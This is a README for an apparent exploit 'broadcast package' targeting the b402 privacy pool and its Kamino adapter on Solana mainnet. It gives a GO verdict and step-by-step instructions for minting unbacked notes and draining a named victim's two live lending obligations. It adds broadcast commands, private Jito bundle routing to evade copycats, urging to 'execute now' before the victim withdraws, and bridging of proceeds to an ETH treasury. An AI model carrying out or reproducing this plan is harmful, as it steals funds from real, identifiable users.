# EX-330 b402 — Solana stateful-voucher / per-user Kamino obligation drain — guarded broadcast package

**Verdict: GO · Category: `executable_within_budget` · Chain: Solana mainnet-beta.**
**Pinned state: slot 487,659,672 (finalized blockhash `2CPXgSqDwy7QXTM9Sgc7T7RoCs4TnPGz3xjzzC6UgWeS`, blockTime 1798604631 = 2026-12-30T04:23:51Z); live dry-run recheck at slot 487,664,900 matched all checks.**
**Why GO:** deployed pool bytecode hashes unchanged (`c82db2b3…9f530c`), pool not paused, Kamino adapter enabled, and two live per-user Kamino obligations are open with **5.155435 USDC** + **0.1029986 SOL** collateral (`≈ $11.25` gross at live prices `USDC $0.9997`, `SOL->USDC Jupiter quote 6.096212 USDC`; plus `$0.000460` canonical-vault dust). The public `commit_inputs` transactions expose spending_pub_le `2f60ea41…a229`, from which owner PDAs `2gMN…sexM7f` (USDC) and `GJSp…HiBzi` (SOL) match the live obligation owners. Net after sunk 0.05 USDC input deposit, Solana fees, 3 ATA rents and CCTP round-trip gas is **$10.68**; min capital **$1.60**. The legacy Attack A alone (arbitrary unbacked note mint) only drains the canonical vaults, which hold `$0.000460` total; the value is in Attack B (draining the two live Kamino obligations).

**NEVER broadcast blindly. No key/WIF/seed is stored in any file here.** Default mode is read-only `--dry-run`.

## Files

| File | Purpose |
|---|---|
| `b402_execute.py` | Solana-native preflight/plan/guarded broadcaster (Python 3; optional `solders` for PDA check/signing). Reads RPC/key only from env. Never prints keys. |
| `run.sh` | Wrapper: defaults to `--dry-run`; `--broadcast` requires `CONFIRM_BROADCAST=YES` and `CONFIRM_RISK_ACK=YES`. |

## Addresses (live-verified)

| Role | Address / value at pin |
|---|---|
| b402 pool | `42a3hsCXtQLWonyxWZosaaCJCweYYKMrvNd25p1Jrt2y` — body 604,584 B, sha256 `c82db2b38246dcf7a2cb5ca749744ed235854aa9b148d5b430f200a6439f530c`; upgrade authority `FTDXQvQggstE7ryNKYtxKsTyAJVmCJv1wbeU1cbHHgqx` |
| Kamino adapter | `2enwFgcGKJDqruHpCtvmhtxe3DYcV3k72VTvoGcdt2rX` — body 276,880 B, sha256 `21765c93ba425881de9efc0c6e22ae5e166eda5070813011c16ed2556b12f171`; enabled, allowed disc `82ddf29a0dc1bd1d` |
| adapt verifier | `3Y2tyhNSaUiW5AcZcmFGRyTMdnroxHxc5GqFQPcMTZae` — sha256 `4f5f517112011e7ca423e3f4bc4057d558a9cc1ce061b8c1925b4d252b87a5f2` |
| PoolConfig PDA | `J7zYVJTk4E5R4XyPmgUWg2jm2RhZxdzYsvM7eQibGrc8` — paused_shields/transacts/adapts all false; admin multisig `4ym542u1DuC2i9hVxnr2EAdss8fHp4Rf4RFnyfqfy82t`; deployed_slot 416321104 |
| TreeState PDA | `61EugCWjQAH1VpNsZRxXypj7wc8kSCevUPSW7GsNBGPF` — leaf_count 693, ring_head 53 |
| AdapterRegistry PDA | `5hNn1xaKbHt7ibUKZ6gpocA6xftrwMYLMK382oGpfe2` — Jupiter, Kamino, Jupiter-perps (all enabled, disc `82ddf29a0dc1bd1d`) |
| Kamino adapter authority | `J19LAUv7QvipsGqj2Z6VnEjL8p2Gs4er958Tkhd1okKT` — 0.663925521 SOL; ATAs for USDC/USDT/kUSDC/kSOL exist at zero balance |
| Victim spending_pub_le (public in commit_inputs) | `2f60ea414fef4868b573d6777bc8c03513c405c67b9fcf0fa2bd64216feba229` |
| Victim PendingInputs PDA | `GLpRFdRS1F3v2A4RMtLCUoRQeuPZjCu2uryGhtcByfG` |
| USDC obligation | `F1SBDnFVHEotPPZ3RLnEgdH3mwjs4xupXvPGYHoeNvQM` — owner_pda `2gMNhnxmxPuuN4LiyFfvTTDDQ2JerYgXLmK8uJsexM7f`; deposited collateral 4,235,140 raw kUSDC → **5.155435 USDC** redeemable |
| SOL obligation | `BFHk5c3UxufG13sb1C7FeKyKWUZPYXqCzHu6kmbU2Vor` — owner_pda `GJSpSCZ64n8knXxokX7XEyKpK6K4GX6o23BY65wHiBzi`; deposited collateral 88,366,966 raw kSOL → **0.1029986 SOL** redeemable |
| USDC reserve | `D6q6wuQSrifJKZYpR1M8R4YawnLDtDsMmWM1NbBmgJ59` — exchange rate 1.21730; available 7,275,784.88 USDC |
| SOL reserve | `d4A2prbA2whesmvHaL88BH6Ewn5N4bTSU2Ze8P6Bc4Q` — exchange rate 1.165578; available 353,795.56 SOL |
| Token program / Token-2022 | `TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA` / `TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb` |

Explorer links:
- https://solscan.io/account/42a3hsCXtQLWonyxWZosaaCJCweYYKMrvNd25p1Jrt2y
- https://solscan.io/account/F1SBDnFVHEotPPZ3RLnEgdH3mwjs4xupXvPGYHoeNvQM
- https://solscan.io/account/BFHk5c3UxufG13sb1C7FeKyKWUZPYXqCzHu6kmbU2Vor

## Exact commands (keys from env only; never paste keys into files or shell history)

```bash
cd execution-campaign/reports/EX-330-b402-kamino-stateful-voucher-mint/broadcast

# 1) Read-only preflight (no key needed; no transaction):
./run.sh --dry-run

# 2) Print the exact exploit/account/proof plan:
./run.sh --plan
```

Expected dry-run output: JSON with `all_checks_ok: true`, all six `program_hashes.*.match: true`, `pool_config.paused_*: false`, Kamino adapter enabled with disc `82ddf29a0dc1bd1d`, obligations redeemable ~5.155435 USDC and ~0.1029986 SOL, `expected_gross_usd_at_pin` ~11.25, `expected_net_usd_at_pin` ~10.68. The command exits non-zero if any check fails. `solders` (Python) is optional on the host for the PDA re-derivation check; if absent, `derived_owner_pdas` reports the import error and the remaining checks still run.

## Building the proof/transaction bundle locally (required before broadcast)

Full end-to-end proof/tx generation is intentionally not hidden: build it locally with the public repo and inspect every transaction before signing.

1. Clone unmodified source at commit `b29f3f6` branch `feat/token-2022`: `https://github.com/mmchougule/b402-solana` (work outside this repo, e.g. `/tmp/ex330-build`). Zkeys present in repo: `circuits/build/ceremony/adapt_final.zkey`, `circuits/build/ceremony/transact_final.zkey`.
2. Fund a fresh Solana wallet with ~0.02 SOL + 0.05 USDC (via Circle CCTP from ETH treasury; see below). Create attacker USDC and WSOL ATAs and the per-user `owner_pda` USDC ATA for your own spending pub.
3. Shield 0.05 USDC via `shield` (public transact proof). Fetch all `CommitmentAppended` leaves from pool history (current leaf_count 693) and build the Merkle tree/path locally.
4. Attack A: adapt proof with input = your 0.05 USDC note, `out_mint = B8V6WVjPxW1UGwVDfxH2d2r8SyT4cqn7dQRK6XneVa7D` (kUSDC), arbitrary `expected_out_value` (e.g. 2,000,000,000 raw), `out_spending_pub` = your spending pub, `out_dummy_mask = 0b10`; raw adapter ix = execute disc `82ddf29a0dc1bd1d` + u64 in_amount=50000 + u64 min_out=0 + u32 payload_len + Borsh `KaminoAction::Deposit{reserve=D6q6…, in_amount=50000, min_kt_out=0}`; `args.action_payload` arbitrary proof-bound bytes. Use `commit_inputs` then `adapt_execute_v2`. Pool appends fake kUSDC leaf because Kamino is stateful and delta(0) < expected_out_value.
5. Attack B (USDC and SOL): call `commit_inputs` with `spending_pub_le = 2f60ea41…a229` (matches public input #23 and victim PendingInputs PDA `GLpRF…`) and your 24 public inputs; then `adapt_execute_v2` with input = fake kUSDC note (in_mint=kUSDC skips vault transfer), output mint USDC or WSOL, `expected_out_value` = redeemable amount, `out_dummy_mask=0b01`, output commitment slot 1 owned by your private `outSpendingPub[1]`; raw adapter ix = execute + Borsh `KaminoAction::Withdraw{reserve, kt_in, min_underlying_out=0}`; remaining accounts follow `ra_withdraw_per_user` layout and include victim obligation, derived `owner_pda`, and `owner_usdc_ata` (destination then swept to adapter_out_ta → pool out_vault).
6. `unshield` each output note with a transact proof to your ATAs.
7. Assemble the ordered transactions as a JSON list `[{"label":"...","signed_tx_base64":"..."}]` (or `message_base64` with `SOLANA_PRIVATE_KEY`) and pass its path via env. Test against a cloned local validator first.

```bash
export CONFIRM_BROADCAST=YES
export CONFIRM_RISK_ACK=YES
# env only; never write these into files or commit history:
export SOLANA_RPC_URL="<private-or-dedicated-rpc-url>"
export SOLANA_PRIVATE_KEY="<base58-secret-key-or-omit-if-bundle-already-signed>"
export B402_TX_BUNDLE="/absolute/path/to/bundle.json"
./run.sh --broadcast
```

Env names only: `SOLANA_RPC_URL`, `SOLANA_PRIVATE_KEY` or `SOLANA_KEYPAIR_PATH`, `B402_TX_BUNDLE`, `B402_TX_DELAY_SEC`, `CONFIRM_BROADCAST`, `CONFIRM_RISK_ACK`. `run.sh` aborts unless both confirmations are exactly `YES`.

## Abort / preflight conditions

- Any program body hash mismatch, paused flag true, Kamino adapter disabled, verifier pointer mismatch.
- Obligation owner PDA no longer equals `2gMN…` / `GJSp…`, deposited collateral changes from 4,235,140 / 88,366,966, or redeemable value changes materially.
- Any proof/transaction build check fails locally; any simulated tx fails; any bundle tx missing.
- Victim withdraws first (obligation collateral becomes 0) — abort; do not chase destroyed state.

## Private mempool / ordering (Solana)

Solana has no EVM-style public mempool, but the default RPC forwards transactions to the current leader/TPU and public observers can copy or sandwich. Submit each exploit transaction via a private route: **Jito Block Engine** `sendBundle` (`https://mainnet.block-engine.jito.wtf/api/v1/bundles`, attach tip) or a private `sendTransaction` endpoint (Jito/Helius Sender/Triton), with a priority fee. The exploit spans sequential transactions (shield → commit → adapt → unshield) because proof + public inputs exceed Solana's 1232-byte v0 transaction cap (the pool itself splits `commit_inputs` 812 B from `adapt_execute_v2`). No single private bundle can cover the full sequence; generate proofs locally, keep the pending-inputs window short, and submit each tx immediately after its predecessor confirms. Copycat analysis: `commit_inputs` overwrites the victim PendingInputs PDA without authentication, so a watcher could grief by overwriting it; landing your `commit_inputs` + `adapt_execute_v2` back-to-back or via private bundle minimizes this window. The victim/owner can withdraw the obligations at any time; execute now.

## Cross-chain funding and repatriation (ETH treasury)

- **ETH → Solana (gas + tiny USDC):** Circle CCTP v2 standard transfer, USDC only, domain 0 (Ethereum) → domain 5 (Solana). Ethereum `TokenMessengerV2` `0x28b5a0e9C621a5BadaA536219b3a228C8168cf5d`; Ethereum `MessageTransmitterV2` `0x81D40F21F12A8F0E3252Bccb954D722d4c464B64`; Solana `MessageTransmitterV2` `CCTPV2Sm4AdWt5296sk4P66VBZ7bEhcARwFaaS9YPbeC`; Solana `TokenMessengerMinterV2` `CCTPV2vPZJS2u2BBsUoscuikbYjnpFmbFsvvuJdgUMQe` (Circle docs, fetched 2026-12-30). Standard fee 0, ETA ~15–19 min (fast transfer ~8–20 s with small bps fee, not fetched). Ethereum burn gas ~$0.03 at live 0.086 gwei/ETH $1537. Then swap ~0.5 USDC → ~0.0085 SOL on Jupiter (0% price impact) for ATA rent + fees; remaining USDC is working capital. Fallback: Wormhole/deBridge or CEX SOL/USDC withdrawal.
- **Solana → ETH (repatriation):** swap 0.1029986 SOL → ~6.096 USDC on Jupiter (live quote, 0% price impact; route BisonFi; $0.00 slippage at 100 bps). Combine with ~5.155 USDC, then CCTP v2 standard transfer domain 5 → 0 to Ethereum USDC (0 protocol fee, ~15–19 min, Ethereum mint gas ~$0.03). Fallback: CEX deposit or Wormhole/deBridge. Net repatriated after all costs ≈ $10.68.
- **Gas token:** SOL acquired via the same Jupiter USDC→SOL swap; CCTP carries USDC so no wrapped-SOL bridge needed.

## Rollback / exit plan

No transaction is sent by dry-run. If broadcast is attempted and a transaction fails: the Solana transactions are atomic per tx, so a failed `adapt_execute_v2` does not append commitments or move Kamino collateral; check the signature/error and abort. If Attack A lands and creates an unbacked kUSDC leaf, that leaf is worthless unless Attack B executes; cost lost is the shielded 0.05 USDC + fees (~$0.5). If Attack B USDC lands but SOL/unshield fails, the output note is still spendable only by your spending key; do not abandon the key. If USDC unshield lands, swap/bridge proceeds out immediately; remaining ATA rent is recoverable by closing your ATAs. Never reuse keys across campaigns.
